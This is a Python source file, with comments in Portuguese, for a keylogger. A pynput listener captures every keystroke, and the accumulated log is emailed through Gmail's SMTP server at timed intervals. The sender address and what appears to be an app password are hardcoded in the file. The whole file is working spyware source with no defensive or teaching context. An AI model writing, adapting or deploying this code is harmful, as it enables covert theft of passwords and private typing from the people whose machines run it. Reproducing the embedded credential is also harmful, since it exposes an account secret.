from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer  

log = ""
#configurações de email
EMAIL_ORIGEM = 'demoteste4@gmail.com'
EMAIL_DESTINO = 'demoteste4@gmail.com'
EMAIL_SENHA = 'mmkn kwrj evdt faeb'

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Keylogger Log'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, EMAIL_SENHA)
            server.sendmail(EMAIL_ORIGEM, EMAIL_DESTINO, msg.as_string())
            server.quit()
        except Exception as e:
            print("Erro ao enviar email:")
        log = ""
        
        #agendar envio de email a cada 1 minuto
Timer(60, enviar_email).start()
        
def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "<"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.esc:
            log += " [ESC] "
        else:
            pass 
        
#Iniciar o listener do teclado

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()  # Iniciar o envio de email
    listener.join()